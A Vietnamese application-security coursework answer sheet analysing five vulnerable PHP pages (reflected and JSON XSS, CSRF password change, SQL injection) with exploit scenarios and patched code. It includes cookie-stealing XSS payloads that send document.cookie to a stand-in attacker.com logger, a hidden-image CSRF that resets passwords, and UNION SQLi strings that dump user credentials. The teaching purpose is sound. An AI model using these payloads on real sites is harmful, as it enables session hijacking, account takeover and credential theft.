# BẢN SỬA BÀI TẬP KHAI THÁC LỖ HỔNG TỪ 1 ĐẾN 5 (CHUẨN BAREM NỘP HỆ THỐNG)
*Hạn nộp: 23:59 ngày 30/11/2026 - Môn: An toàn ứng dụng (Tốt nghiệp 2)*  
*Phương pháp trình bày: Chuẩn barem chấm thi viết tay 4 bước của giảng viên (ngắn gọn, súc tích, đi thẳng vào bản chất).*

---

## BÀI TẬP 01: PHÂN TÍCH VÀ VÁ LỖ HỔNG TRANG CHÀO MỪNG (hello.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Giao diện form gồm 2 ô nhập liệu: `firstname` (Họ), `lastname` (Tên) và nút `Go`. Người dùng nhập dữ liệu và gửi yêu cầu bằng phương thức GET:  
  `GET /hello.php?firstname=<giá_trị>&lastname=<giá_trị>&form=submit HTTP/1.1`
- **Server:**
  - Nhận tham số qua `$_GET["firstname"]` và `$_GET["lastname"]` (Dòng 19, 21, 22).
  - Kiểm tra: Nếu một trong hai trường rỗng (`""`) $\to$ in thông báo lỗi: `Please enter both fields...` (Dòng 24–26).
  - Nếu cả hai có dữ liệu $\to$ in trực tiếp ra phản hồi HTML: `Welcome $firstname $lastname` (Dòng 28–30).

### 2. Phân tích lỗ hổng và chỉ rõ dòng mã lỗi (0.5đ)
- **Tên lỗ hổng:** **Reflected Cross-Site Scripting (Reflected XSS)**.
- **Dòng mã nguồn lỗi:**
  - **Dòng 21, 22:** Lấy trực tiếp dữ liệu từ `$_GET` mà **không lọc hay kiểm tra dữ liệu đầu vào (Input Validation)**.
  - **Dòng 30:** `echo "Welcome " . $firstname . " " . $lastname;` $\to$ In thẳng biến ra trình duyệt mà **không mã hóa đầu ra (Output Encoding)**.
- **Bản chất:** Kẻ tấn công chèn mã JavaScript độc hại; máy chủ phản chiếu nguyên vẹn mã này về trình duyệt nạn nhân khiến trình duyệt thực thi.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Bước 1: Thăm dò & Xác thực lỗ hổng (PoC):**
  - Giả định mục tiêu: `http://abc.com/hello.php`.
  - Nhập vào form: `firstname` = `<script>alert('XSS')</script>`, `lastname` = `test` *(Bắt buộc nhập trường thứ 2 để không dính bẫy kiểm tra rỗng ở dòng 24)*.
  - URL sinh ra: `http://abc.com/hello.php?firstname=%3Cscript%3Ealert('XSS')%3C/script%3E&lastname=test`
  - Kết quả: Server trả về `Welcome <script>alert('XSS')</script> test`. Trình duyệt thực thi script và bật popup alert $\to$ **Xác nhận có lỗ hổng**.
- **Bước 2: Tấn công đánh cắp Cookie chiếm phiên (Session Hijacking):**
  - Server attacker dựng file `http://attacker.com/get.php`:
    ```php
    <?php if(isset($_GET['c'])) file_put_contents('cookie.txt', $_GET['c']."\n", FILE_APPEND); ?>
    ```
  - Tạo link độc hại:
    `http://abc.com/hello.php?firstname=<script>document.location='http://attacker.com/get.php?c='%2Bdocument.cookie;</script>&lastname=member`
  - Lừa nạn nhân (đã đăng nhập) click link $\to$ Cookie phiên gửi về `attacker.com`. Kẻ tấn công lấy cookie và gắn vào trình duyệt qua tiện ích Cookie Editor để chiếm phiên đăng nhập.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Nguyên tắc:** Áp dụng **Output Encoding** bằng hàm `htmlspecialchars($data, ENT_QUOTES, 'UTF-8')`.
- **Sửa mã nguồn tại dòng 21–22:**
  ```php
  21:     $firstname = htmlspecialchars(trim($_GET["firstname"]), ENT_QUOTES, 'UTF-8');
  22:     $lastname  = htmlspecialchars(trim($_GET["lastname"]), ENT_QUOTES, 'UTF-8');
  ```
- **Tác dụng:** Chuyển đổi `<` $\to$ `&lt;`, `>` $\to$ `&gt;`, `"` $\to$ `&quot;`, `'` $\to$ `&#039;`. Payload bị biến thành văn bản thuần túy (plain text), không bị thực thi.

---

## BÀI TẬP 02: PHÂN TÍCH VÀ VÁ LỖ HỔNG TÌM KIẾM PHIM MARVEL (movies.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Trang web có ô tìm kiếm phim (`title`) và nút `Search`. Người dùng nhập tên phim gửi request GET:  
  `GET /movies.php?title=<tên_phim>&action=search HTTP/1.1`
- **Server:**
  - Nhận tham số qua `$_GET["title"]`. Kiểm tra đối chiếu với mảng danh sách `$movies` (Marvel).
  - Nếu có phim $\to$ gán chuỗi JSON `$string = '{"movies":[{"response":"Yes! We have that movie..."}]}'`.
  - Nếu không có $\to$ nối thẳng `$title` vào chuỗi JSON: `$string = '{"movies":[{"response":"' . $title . '??? Sorry, we don&#039;t have that movie :("}]}'`.
  - In biến `$string` vào khối `<script>`: `var JSONResponseString = '<?php echo $string ?>';`.
  - Trình duyệt parse JSON bằng `JSON.parse()` và hiển thị kết quả ra thẻ `<div id="result">` qua thuộc tính `innerHTML`.

### 2. Phân tích lỗ hổng và chỉ rõ dòng mã lỗi (0.5đ)
- **Tên lỗ hổng:** **JSON Reflected & DOM-based Cross-Site Scripting (XSS)**.
- **Dòng mã nguồn lỗi:**
  - **Dòng 10:** `$string = '{"movies":[{"response":"' . $title . '??? Sorry..."}]}'` $\to$ Nối trực tiếp biến người dùng vào chuỗi JSON mà không mã hóa cú pháp.
  - **Dòng 30:** `var JSONResponseString = '<?php echo $string ?>';` $\to$ In chuỗi trực tiếp bên trong cặp thẻ `<script>`.
  - **Dòng 32:** `document.getElementById("result").innerHTML = ...;` $\to$ Gán dữ liệu vào DOM qua `innerHTML` (DOM XSS Sink).
- **Bản chất:** Trình duyệt ưu tiên phân tích cú pháp HTML trước JavaScript. Khi kẻ tấn công chèn chuỗi `</script>`, trình duyệt lập tức đóng thẻ script hiện tại và thực thi thẻ script mới đứng phía sau.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Bước 1: Thăm dò & Xác thực lỗ hổng (PoC):**
  - Kẻ tấn công nhập vào ô `Search`: `</script><script>alert('XSS_JSON')</script>`
  - URL tạo ra: `http://abc.com/movies.php?title=%3C/script%3E%3Cscript%3Ealert('XSS_JSON')%3C/script%3E&action=search`
  - Mã nguồn HTML trả về:
    ```html
    <script>
        var JSONResponseString = '{"movies":[{"response":"</script><script>alert('XSS_JSON')</script>??? Sorry..."}]}';
    </script>
    ```
  - Trình duyệt đóng script thứ nhất tại `</script>` và thực thi ngay `<script>alert('XSS_JSON')</script>` $\to$ **Khai thác thành công**.
- **Bước 2: Tấn công đánh cắp Cookie phiên:**
  - Payload URL độc hại:
    `http://abc.com/movies.php?title=</script><script>document.location='http://attacker.com/get.php?c='%2Bdocument.cookie;</script>&action=search`
  - Lừa nạn nhân click $\to$ Cookie phiên gửi về server kẻ tấn công $\to$ Chiếm phiên làm việc.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Nguyên tắc:** Dùng hàm `json_encode()` với cờ lọc ký tự đặc biệt phía Server, và dùng `textContent` phía Client.
- **Sửa mã nguồn tại Server (Dòng 10):**
  ```php
  10: else {
  11:     $data = array("movies" => array(array("response" => $title . "??? Sorry, we don't have that movie :(")));
  12:     $string = json_encode($data, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP);
  13: }
  ```
- **Sửa mã nguồn tại Client (Dòng 32):**
  ```javascript
  32: document.getElementById("result").textContent = JSONResponse.movies[0].response;
  ```
- **Tác dụng:** `JSON_HEX_TAG` chuyển `<` thành `\u003C`, `>` thành `\u003E`, triệt tiêu hoàn toàn khả năng đóng thẻ `</script>`.

---

## BÀI TẬP 03: PHÂN TÍCH VÀ VÁ LỖ HỔNG BÌNH CHỌN PHIM (vote.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:**
  - Nếu chưa có tên $\to$ hiển thị form yêu cầu nhập `name`.
  - Người dùng nhập tên và gửi: `GET /vote.php?name=<tên>&action=vote HTTP/1.1`.
- **Server:**
  - Nhận `$_GET["name"]`. Truy vấn danh sách phim từ CSDL bằng lệnh `SELECT * FROM movies`.
  - Hiển thị bảng phim kèm liên kết bình chọn: `<a href=vote.php?movie=<?php echo $row["id"]; ?>&name=<?php echo $name;?>&action=vote>Vote</a>`.
  - Khi người dùng click Vote, tham số `movie` và `name` được gửi tới chức năng tăng lượt bình chọn cho phim tương ứng.

### 2. Phân tích lỗ hổng và chỉ rõ dòng mã lỗi (0.5đ)
- **Lỗ hổng 1: XSS trong thuộc tính thẻ `<a>`:**
  - Dòng in liên kết: `...&name=<?php echo $name;?>...` in trực tiếp biến `$name` mà không có dấu bao bọc thuộc tính và không qua `htmlspecialchars()`.
- **Lỗ hổng 2: SQL Injection tại tham số bình chọn `movie`:**
  - Khi xử lý vote: câu lệnh SQL dạng `UPDATE movies SET votes = votes + 1 WHERE id = " . $_GET["movie"]` nối trực tiếp tham số số nguyên mà không kiểm tra hay ép kiểu.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Kịch bản 1: Khai thác XSS qua tham số `name`:**
  - Kẻ tấn công nhập: `name="><script>document.location='http://attacker.com/get.php?c='+document.cookie</script><a f="`
  - Mã HTML sinh ra bị bẻ ngoặc thẻ `<a>` và chèn script đánh cắp cookie.
- **Kịch bản 2: Khai thác SQL Injection qua tham số `movie`:**
  - Thăm dò: `vote.php?movie=1 OR 1=1&action=vote` $\to$ CSDL cập nhật toàn bộ các dòng.
  - Trích xuất dữ liệu qua UNION:
    `vote.php?movie=-1 UNION SELECT 1,database(),user(),version(),5-- -&name=test&action=vote` $\to$ Lấy thông tin phiên bản và tên CSDL.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Khắc phục XSS:** Đặt thuộc tính `href` trong nháy kép và dùng `htmlspecialchars()`:
  ```php
  <a href="vote.php?movie=<?php echo (int)$row["id"]; ?>&name=<?php echo htmlspecialchars($name, ENT_QUOTES, 'UTF-8'); ?>&action=vote">Vote</a>
  ```
- **Khắc phục SQL Injection:** Ép kiểu số nguyên và dùng Prepared Statements:
  ```php
  $movie_id = (int)$_GET["movie"];
  $stmt = $link->prepare("UPDATE movies SET votes = votes + 1 WHERE id = ?");
  $stmt->bind_param("i", $movie_id);
  $stmt->execute();
  ```

---

## BÀI TẬP 04: PHÂN TÍCH VÀ VÁ LỖ HỔNG ĐỔI MẬT KHẨU (password_change.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Form đổi mật khẩu gồm ô `password_new`, `password_conf` và nút `Change` gửi bằng phương thức GET.
- **Server:**
  - Nhận dữ liệu qua `$_REQUEST`. Kiểm tra nếu mật khẩu không rỗng và 2 lần nhập khớp nhau.
  - Lấy tài khoản người dùng từ session: `$login = $_SESSION["login"]`.
  - Xử lý mật khẩu mới: băm bằng hàm `hash("sha1", $password_new, false)`.
  - Thực thi câu lệnh cập nhật CSDL: `UPDATE users SET password = '$password_new' WHERE login = '$login'`.
  - Thông báo: *"The password has been changed!"*.

### 2. Phân tích lỗ hổng và chỉ rõ dòng mã lỗi (0.5đ)
- **Lỗ hổng 1: Gửi mật khẩu qua phương thức GET (`<form method="GET">`):** Mật khẩu lộ trên thanh địa chỉ, lưu trong lịch sử duyệt web và log server.
- **Lỗ hổng 2: Cross-Site Request Forgery (CSRF):** Form không có Anti-CSRF Token để xác thực yêu cầu bắt nguồn từ người dùng hợp lệ.
- **Lỗ hổng 3: Thiếu xác thực mật khẩu cũ (Broken Authentication):** Không bắt buộc người dùng xác nhận lại mật khẩu hiện tại trước khi đổi.
- **Lỗ hổng 4: Thuật toán băm yếu:** Dùng `SHA1` không có salt, dễ bị giải mã bằng Rainbow Table.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Kịch bản tấn công CSRF ép đổi mật khẩu:**
  - Kẻ tấn công tạo một trang web bẫy chứa mã tự động gửi request đổi mật khẩu:
    ```html
    <img src="http://abc.com/password_change.php?password_new=Hacked123!&password_conf=Hacked123!&action=change" width="0" height="0" />
    ```
  - Kẻ tấn công gửi link trang bẫy cho nạn nhân (đang đăng nhập trên `abc.com`).
  - Khi nạn nhân mở trang web bẫy, trình duyệt tự động gửi GET request kèm session cookie của nạn nhân.
  - CSDL cập nhật mật khẩu mới thành `Hacked123!`. Kẻ tấn công chiếm quyền điều khiển tài khoản hoàn toàn.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
1. Chuyển phương thức form sang `POST`.
2. Yêu cầu nhập mật khẩu hiện tại (`password_old`) và kiểm tra bằng `password_verify()`.
3. Tạo và kiểm tra Anti-CSRF Token ngẫu nhiên: `$_POST["csrf_token"] === $_SESSION["csrf_token"]`.
4. Băm mật khẩu bằng thuật toán chuẩn **BCRYPT** (`password_hash()`).
5. Dùng Prepared Statements khi cập nhật CSDL:

*(Mã nguồn sửa an toàn):*
```php
if($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST["action"])) {
    // 1. Kiểm tra CSRF Token
    if(!hash_equals($_SESSION["csrf_token"], $_POST["csrf_token"])) die("CSRF Token Invalid!");
    
    // 2. Xác thực mật khẩu cũ
    $stmt = $link->prepare("SELECT password FROM users WHERE login = ?");
    $stmt->bind_param("s", $_SESSION["login"]);
    $stmt->execute();
    $res = $stmt->get_result()->fetch_assoc();
    if(!password_verify($_POST["password_old"], $res["password"])) die("Mật khẩu cũ không chính xác!");
    
    // 3. Kiểm tra khớp & Băm BCRYPT mật khẩu mới
    if($_POST["password_new"] === $_POST["password_conf"] && !empty($_POST["password_new"])) {
        $hash = password_hash($_POST["password_new"], PASSWORD_BCRYPT);
        $up = $link->prepare("UPDATE users SET password = ? WHERE login = ?");
        $up->bind_param("ss", $hash, $_SESSION["login"]);
        $up->execute();
        $message = "Đổi mật khẩu thành công!";
    }
}
```

---

## BÀI TẬP 05: PHÂN TÍCH VÀ VÁ LỖ HỔNG TÌM KIẾM PHIM SQLi (search.php)

### 1. Mô tả hoạt động của ứng dụng (0.5đ)
- **Client:** Biểu mẫu tìm kiếm phim gồm ô nhập `title` và nút `Search` gửi qua phương thức GET.
- **Server:**
  - Nhận tham số qua `$_GET["title"]`. Nối trực tiếp vào câu lệnh SQL:  
    `$sql = "SELECT * FROM movies WHERE title LIKE '%".$title."%'";`
  - Thực thi qua `mysql_query()`. Nếu có lỗi CSDL thì ngắt chương trình và in thẳng lỗi ra màn hình: `die("Error: " . mysql_error());`.
  - Nếu tìm thấy dữ liệu $\to$ dùng vòng lặp `while` in 5 cột hiển thị ra bảng: Title, Release year, Character, Genre, IMDb.

### 2. Phân tích lỗ hổng và chỉ rõ dòng mã lỗi (0.5đ)
- **Tên lỗ hổng:** **SQL Injection (In-Band UNION-based & Error-based)**.
- **Dòng mã nguồn lỗi:**
  - Dòng nối chuỗi SQL: `$sql = "SELECT * FROM movies WHERE title LIKE '%".$title."%'";` không lọc dấu nháy đơn và ký tự đặc biệt.
  - Dòng bẫy lỗi: `die("Error: " . mysql_error());` làm lộ cấu trúc CSDL nội bộ.

### 3. Kịch bản khai thác chi tiết (1.0đ)
- **Bước 1: Thăm dò & Xác thực lỗi:**
  - Nhập `title = '` $\to$ Server báo lỗi cú pháp: `Error: You have an error in your SQL syntax...` $\to$ **Xác nhận dính SQLi**.
- **Bước 2: Xác định số cột bằng UNION SELECT:**
  - Thử bẻ ngoặc nháy đơn và mệnh đề LIKE: `title = %' UNION SELECT 1,2,3,4,5,6,7 -- -`
  - Kết quả hiển thị các số trên bảng $\to$ **Xác định bảng `movies` có đúng 7 cột**.
- **Bước 3: Trích xuất CSDL và tài khoản người dùng:**
  - Lấy tên CSDL và người dùng hiện tại:  
    `title = %' UNION SELECT 1,database(),user(),version(),5,6,7 -- -`
  - Lấy danh sách bảng:  
    `title = %' UNION SELECT 1,table_name,3,4,5,6,7 FROM information_schema.tables WHERE table_schema=database() -- -`
  - Trích xuất tài khoản và mật khẩu bảng `users`:  
    `title = %' UNION SELECT 1,login,password,email,5,6,7 FROM users -- -`  
    $\to$ Kẻ tấn công thu thập được toàn bộ tài khoản và hash mật khẩu của hệ thống.

### 4. Đề xuất giải pháp và sửa mã nguồn an toàn (1.0đ)
- **Nguyên tắc:** Dùng **Prepared Statements** tham số hóa mệnh đề `LIKE` và tắt in lỗi `mysql_error()`.
- **Mã nguồn sửa an toàn (dùng mysqli):**
  ```php
  if(isset($_GET["title"])) {
      $title = $_GET["title"];
      // Tham số hóa an toàn với ký tự đại diện %
      $stmt = $link->prepare("SELECT title, release_year, main_character, genre, imdb FROM movies WHERE title LIKE ?");
      $search_term = "%" . $title . "%";
      $stmt->bind_param("s", $search_term);
      $stmt->execute();
      $recordset = $stmt->get_result();
      
      if($recordset->num_rows != 0) {
          while($row = $recordset->fetch_assoc()) {
              // In kết quả kèm htmlspecialchars
              echo "<tr><td>" . htmlspecialchars($row["title"]) . "</td>...</tr>";
          }
      } else {
          echo "<tr><td colspan='5'>No movies were found!</td></tr>";
      }
  }
  ```
- **Tác dụng:** Dữ liệu người dùng nhập luôn được coi là giá trị tham số thuần túy, không thể thay đổi cấu trúc logic câu lệnh SQL.
